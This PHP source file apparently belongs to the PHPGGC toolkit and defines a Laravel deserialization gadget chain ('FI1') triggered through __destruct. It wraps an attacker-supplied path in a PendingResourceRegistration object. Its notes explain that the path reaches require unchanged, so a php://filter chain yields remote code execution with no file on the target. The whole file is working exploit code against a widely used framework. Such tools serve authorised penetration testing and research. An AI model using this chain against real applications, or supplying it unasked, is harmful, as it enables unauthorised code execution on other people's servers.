<?php

namespace GadgetChain\Laravel;

class FI1 extends \PHPGGC\GadgetChain\FileInclude
{
    public static $version = '5.8.0 <= 13.49.0+';
    public static $vector = '__destruct';
    public static $author = 'Rémi Matasse (Synacktiv)';
    public static $information = 'The path is given to require without any change, so every wrapper
    accepted by include works. A php://filter chain therefore turns this file
    include into code execution without any file on the target:
    https://www.synacktiv.com/en/publications/php-filters-chain-what-is-it-and-how-to-use-it';

    public function generate(array $parameters)
    {
        return new \Illuminate\Routing\PendingResourceRegistration(
            $parameters['remote_path']
        );
    }
}
